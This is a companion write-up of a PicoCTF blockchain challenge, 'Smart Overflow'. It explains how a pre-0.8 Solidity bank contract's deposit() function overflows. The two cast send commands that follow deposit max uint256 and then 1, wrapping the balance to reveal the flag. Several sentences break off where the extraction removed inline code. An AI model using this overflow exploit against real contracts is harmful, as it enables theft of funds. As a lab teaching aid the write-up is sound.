# Smart Overflow

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5056D85696EC4114`
> Repository: La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC
> Original path: Blockchain/smart_overflow.md
> Source: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/Blockchain/smart_overflow.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome! The contract tracks balances using uint256 math. It should be impossible to get the flag... The challenge provides: an Ethereum RPC node a deployed bank contract a funded player wallet a web dashboard showing the challenge status The goal is to exploit an integer overflow in the bank’s balance logic to reveal the flag.

## Concept

The Solidity contract uses uint256 arithmetic to track balances. The vulnerable logic is in the deposit() function: The important condition is: This can only become true if the addition overflows. In Solidity versions before 0.8, unsigned integer arithmetic wraps modulo 2^256. That means: So if the balance is first set to the maximum possible uint256, then adding 1 causes the value to wrap to 0, which satisfies the overflow check and reveals the flag.

## Objective

Reproduce the documented solution for Smart Overflow and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Exploitation Strategy
- Step 1 — Deposit Maximum `uint256

## Phases

### analysis: Initial Analysis

The Solidity contract uses uint256 arithmetic to track balances. The vulnerable logic is in the deposit() function: The important condition is: This can only become true if the addition overflows. In Solidity versions before 0.8, unsigned integer arithmetic wraps modulo 2^256. That means: So if the balance is first set to the maximum possible uint256, then adding 1 causes the value to wrap to 0, which satisfies the overflow check and reveals the flag.

Documented artifact:
function deposit(uint256 amount) external {
    uint256 oldBalance = balances[msg.sender];
    balances[msg.sender] = balances[msg.sender] + amount;

    emit Deposit(msg.sender, amount);
    if (!revealed && balances[msg.sender] < amount) {
        revealed = true;
        emit FlagRevealed(flag);
    }
}

**Expected:** (2^256 - 1) + 1 = 0   mod 2^256

### analysis: Initial Analysis (command 2)

The Solidity contract uses uint256 arithmetic to track balances. The vulnerable logic is in the deposit() function: The important condition is: This can only become true if the addition overflows. In Solidity versions before 0.8, unsigned integer arithmetic wraps modulo 2^256. That means: So if the balance is first set to the maximum possible uint256, then adding 1 causes the value to wrap to 0, which satisfies the overflow check and reveals the flag.

Documented artifact:
balances[msg.sender] < amount

**Expected:** (2^256 - 1) + 1 = 0   mod 2^256

### exploitation: Exploitation Strategy

The attack consists of two deposits: 1. Deposit the maximum possible uint256 value 2. Deposit 1 This causes: The contract detects the overflow and emits the flag.

**Expected:** max_uint256 + 1 = 0

### analysis: Step 1 — Deposit Maximum `uint256`

The maximum value of uint256 is: Send the first transaction: This sets the internal balance to 2^256 - 1.

```bash
cast send  \
"deposit(uint256)" \
115792089237316195423570985008687907853269984665640564039457584007913129639935 \
--rpc-url  \
--private-key  \
--gas-limit 100000 \
--legacy
```

**Expected:** 115792089237316195423570985008687907853269984665640564039457584007913129639935

### analysis: Step 2 — Deposit 1 More

Now deposit one additional unit: This causes the balance to overflow: Now the condition becomes: which is true, so the contract reveals the flag.

```bash
cast send  \
"deposit(uint256)" \
1 \
--rpc-url  \
--private-key  \
--gas-limit 100000 \
--legacy
```

**Expected:** (2^256 - 1) + 1 = 0
...
0 < 1

### analysis: Result

The dashboard updates to show: and the contract emits the flag.

**Expected:** Overflow Triggered!

## Lessons Learned

- Solidity versions before 0.8 do not automatically check for integer overflow
- Unsigned integer arithmetic wraps modulo 2^256
- Overflow bugs can break security assumptions in financial logic
- A condition like newBalance < amount can be used to detect overflow
- Never rely on unchecked arithmetic for security-critical smart contract state

## Source

- Repository: `La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC`
- Path: `Blockchain/smart_overflow.md`
- Commit: `d7983165cb1784b022a2faaf485b62fcc30280e2`
- URL: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/Blockchain/smart_overflow.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
